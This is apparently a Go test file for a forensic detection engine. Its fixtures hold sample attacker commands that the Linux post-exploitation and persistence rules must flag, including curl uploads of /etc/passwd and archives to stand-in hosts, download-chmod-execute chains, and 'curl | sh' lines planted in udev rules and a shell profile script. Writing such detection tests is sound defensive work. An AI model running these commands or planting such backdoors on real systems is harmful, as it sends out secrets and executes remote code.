package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestLinuxShellPostExploit_Wave2Enhancements(t *testing.T) {
	base := time.Date(2026, 3, 15, 12, 0, 0, 0, time.UTC)
	mk := func(id, cmd string, off time.Duration) model.Event {
		return model.Event{
			ID:           id,
			CaseID:       "case-w2-pe",
			Host:         "SRV-LNX",
			User:         "dev",
			EventType:    model.EventBashHistoryCommand,
			ArtifactType: model.ArtifactBashHistory,
			CommandLine:  cmd,
			Timestamp:    base.Add(off),
		}
	}

	rule := linuxShellPostExploit{}

	positives := []struct {
		name string
		evs  []model.Event
	}{
		{
			"curl-upload-ftp-no-http",
			[]model.Event{mk("p1", "curl -T /tmp/archive.tgz ftp://198.51.100.10/upload/", 0)},
		},
		{
			"curl-bundled-sT",
			[]model.Event{mk("p2", "curl -sT /etc/passwd https://upload.example.invalid/p", 0)},
		},
		{
			"curl-upload-file-bare-host",
			[]model.Event{mk("p3", "curl --upload-file /tmp/loot.zip 198.51.100.10:8080/loot.zip", 0)},
		},
		{
			"single-line-wget-chmod-exec",
			[]model.Event{mk("p4", "wget http://198.51.100.10/agent -O /tmp/agent && chmod +x /tmp/agent && /tmp/agent --bg", 0)},
		},
		{
			"multi-line-curl-chmod-exec-sequence",
			[]model.Event{
				mk("s1", "curl -sLo /tmp/updater http://198.51.100.10/updater", 0),
				mk("s2", "chmod 755 /tmp/updater", 5*time.Second),
				mk("s3", "/tmp/updater --daemon", 10*time.Second),
			},
		},
		{
			"hidden-exec-local-share",
			[]model.Event{mk("p5", "~/.local/share/metrics/collector --start", 0)},
		},
		{
			"hidden-exec-home-local-share-interp",
			[]model.Event{mk("p6", "python3 /home/dev/.local/share/helper/sync.py", 0)},
		},
		{
			"hidden-exec-tmp-dot",
			[]model.Event{mk("p7", "nohup /tmp/.cache/beacon >/dev/null 2>&1 &", 0)},
		},
		{
			"hidden-exec-dev-shm-dot",
			[]model.Event{mk("p8", "bash /dev/shm/.X11-unix/run.sh", 0)},
		},
	}

	for _, tc := range positives {
		t.Run(tc.name, func(t *testing.T) {
			fs := rule.Evaluate(tc.evs)
			if len(fs) != 1 {
				t.Fatalf("expected 1 finding for %s, got %d: %+v", tc.name, len(fs), fs)
			}
			if fs[0].Severity != model.SeverityHigh {
				t.Errorf("severity = %q, want high", fs[0].Severity)
			}
		})
	}

	negatives := []model.Event{
		mk("n1", "curl --connect-timeout 5 -s https://api.example.invalid/ping", 0),
		mk("n2", "ls -la /tmp/.X11-unix", time.Second),
		mk("n3", "rm -f /tmp/.lock", 2*time.Second),
		mk("n4", "mkdir -p ~/.local/share/myapp", 3*time.Second),
		mk("n5", "cat /dev/shm/.status", 4*time.Second),
	}
	if fs := rule.Evaluate(negatives); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign commands, got %d: %+v", len(fs), fs)
	}
}

func TestLinuxNoisyRulesFalsePositiveTuning(t *testing.T) {
	ts := time.Date(2026, 3, 15, 14, 0, 0, 0, time.UTC)

	t.Run("linux-nonstandard-suid-sgid", func(t *testing.T) {
		r := linuxNonStandardSUIDRule{}
		evs := []model.Event{
			// Stock Ubuntu/Debian allowlisted paths must NOT fire even if flagged non_standard_special_bit=true.
			{ID: "a1", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/snap/core22/1663/usr/bin/sudo", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a2", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/libexec/polkit-agent-helper-1", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a3", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/lib/policykit-1/polkit-agent-helper-1", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a4", CaseID: "c1", Host: "u1", EventType: eventLinuxSGIDBinary, FilePath: "/usr/lib/evolution/camel-lock-helper-1.2", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a5", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/lib/xorg/Xorg.wrap", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a6", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/bin/vmware-user-suid-wrapper", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a7", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/sbin/pppd", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a8", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/sbin/mount.nfs", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "a9", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/bin/ksu", Extra: map[string]string{"non_standard_special_bit": "true"}},
			// Real malicious SUID binary in /tmp/ksu MUST still fire!
			{ID: "m1", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/tmp/ksu", Extra: map[string]string{"non_standard_special_bit": "true"}},
			{ID: "m2", CaseID: "c1", Host: "u1", EventType: eventLinuxSUIDBinary, FilePath: "/usr/bin/evil_suid", Extra: map[string]string{"non_standard_special_bit": "true"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 malicious SUID findings, got %d: %+v", len(got), got)
		}
	})

	t.Run("linux-suid-or-dev-hidden-file", func(t *testing.T) {
		r := linuxSUIDOrDevHiddenFile{}
		evs := []model.Event{
			// Allowlisted benign hidden paths -> NO fire.
			{ID: "h1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/usr/lib/libreoffice/share/.registry/main.xcd", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "h2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/tmp/snap-private-tmp/snap.firefox/tmp/.X0-lock", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "h3", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/tmp/.X0-lock", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "h4", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/tmp/.ICE-unix", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "h5", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemModified, FilePath: "/tmp/.X11-unix", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			// Malicious archive/binary inside /dev/shm/.X11-unix/ MUST STILL FIRE!
			{ID: "m1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemCreated, FilePath: "/dev/shm/.X11-unix/exfil.tar.gz", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
			{ID: "m2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: model.EventFilesystemCreated, FilePath: "/dev/shm/.X11-unix/implant", Extra: map[string]string{"anti_forensic_flag": "dot_hidden_system_path"}},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 findings for /dev/shm/.X11-unix/*, got %d: %+v", len(got), got)
		}
	})

	t.Run("linux-udev-or-ldpreload-persistence", func(t *testing.T) {
		r := linuxUdevOrLDPreloadPersistence{}
		evs := []model.Event{
			// Stock vendor rules under /usr/lib/udev/rules.d/ -> NO fire.
			{ID: "u1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/56-hpmud.rules", "command": `/bin/sh -c 'nohup /usr/bin/hp-config_usb_printer $env{BUSNUM}:$env{DEVNUM}'`}},
			{ID: "u2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/70-libfprint-2.rules", "command": `/bin/sh -c 'echo auto > /sys$devpath/power/control'`}},
			{ID: "u3", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/73-special-net-names.rules", "command": `/bin/sh -c 'read link < /sys$devpath/ifindex'`}},
			{ID: "u4", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/84-nm-drivers.rules", "command": `/bin/sh -c 'ethtool -i $name'`}},
			{ID: "u5", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/90-alsa-restore.rules", "command": `/bin/sh -c '/usr/sbin/alsactl restore'`}},
			// Tampered vendor rule with curl/bash -c -> MUST fire!
			{ID: "m1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/80-net.rules", "command": `/bin/bash -c 'curl http://198.51.100.10/p.sh | sh'`}},
			// Tampered vendor rule with /tmp/ payload -> MUST fire!
			{ID: "m2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/60-local.rules", "command": `/bin/sh -c '/tmp/.beacon'`}},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 tampered udev findings, got %d: %+v", len(got), got)
		}
	})

	t.Run("linux-shell-profile-persistence", func(t *testing.T) {
		r := linuxShellProfilePersistence{}
		evs := []model.Event{
			// Stock /etc/profile.d/vte-2.91.sh lines -> NO fire.
			{ID: "v1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "shell_profile", "config_file": "/etc/profile.d/vte-2.91.sh", "command": `PROMPT_COMMAND+=(__vte_osc7)`}},
			{ID: "v2", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "shell_profile", "config_file": "/etc/profile.d/vte-2.91.sh", "command": `if [ -n "${BASH_VERSION:-}" ]; then PROMPT_COMMAND="__vte_prompt_command"; fi`}},
			// Backdoored /etc/profile.d/vte-2.91.sh -> MUST fire!
			{ID: "m1", CaseID: "c1", Host: "u1", Timestamp: ts, EventType: eventLinuxPersistenceEntry, Extra: map[string]string{"persistence_kind": "shell_profile", "config_file": "/etc/profile.d/vte-2.91.sh", "command": `__vte_prompt_command; curl -s http://198.51.100.10/x | bash`}},
		}
		got := r.Evaluate(evs)
		if len(got) != 1 {
			t.Fatalf("expected 1 backdoored vte finding, got %d: %+v", len(got), got)
		}
	})

	t.Run("linux-log-tampering-default-zero-btmp", func(t *testing.T) {
		r := linuxLogTamperingOrDevNullSymlink{}
		installTS := ts.Add(-30 * 24 * time.Hour)

		evs := []model.Event{
			// 1. Default 0-byte /var/log/btmp (mtime == crtime == ctime) -> NO fire.
			{
				ID: "b-benign", CaseID: "c1", Host: "host-clean", Timestamp: installTS,
				EventType: model.EventFilesystemModified, FilePath: "/var/log/btmp",
				Extra: map[string]string{
					"anti_forensic_flag": "zeroed_log_file",
					"mtime":              installTS.Format(time.RFC3339),
					"ctime":              installTS.Format(time.RFC3339),
					"crtime":             installTS.Format(time.RFC3339),
				},
			},
			// 2. Actively truncated 0-byte /var/log/btmp (mtime 30 days after crtime) -> MUST fire.
			{
				ID: "b-trunc", CaseID: "c1", Host: "host-trunc", Timestamp: ts,
				EventType: model.EventFilesystemModified, FilePath: "/var/log/btmp",
				Extra: map[string]string{
					"anti_forensic_flag": "zeroed_log_file",
					"mtime":              ts.Format(time.RFC3339),
					"ctime":              ts.Format(time.RFC3339),
					"crtime":             installTS.Format(time.RFC3339),
				},
			},
			// 3. /var/log/btmp symlinked to /dev/null -> MUST fire.
			{
				ID: "b-symlink", CaseID: "c1", Host: "host-sym", Timestamp: ts,
				EventType: model.EventFilesystemCreated, FilePath: "/var/log/btmp",
				Extra: map[string]string{
					"anti_forensic_flag": "log_devnull_symlink",
					"symlink_target":     "/dev/null",
				},
			},
		}
		got := r.Evaluate(evs)
		if len(got) != 2 {
			t.Fatalf("expected 2 btmp tampering findings (truncated + symlink, NOT benign default), got %d: %+v", len(got), got)
		}
	})
}
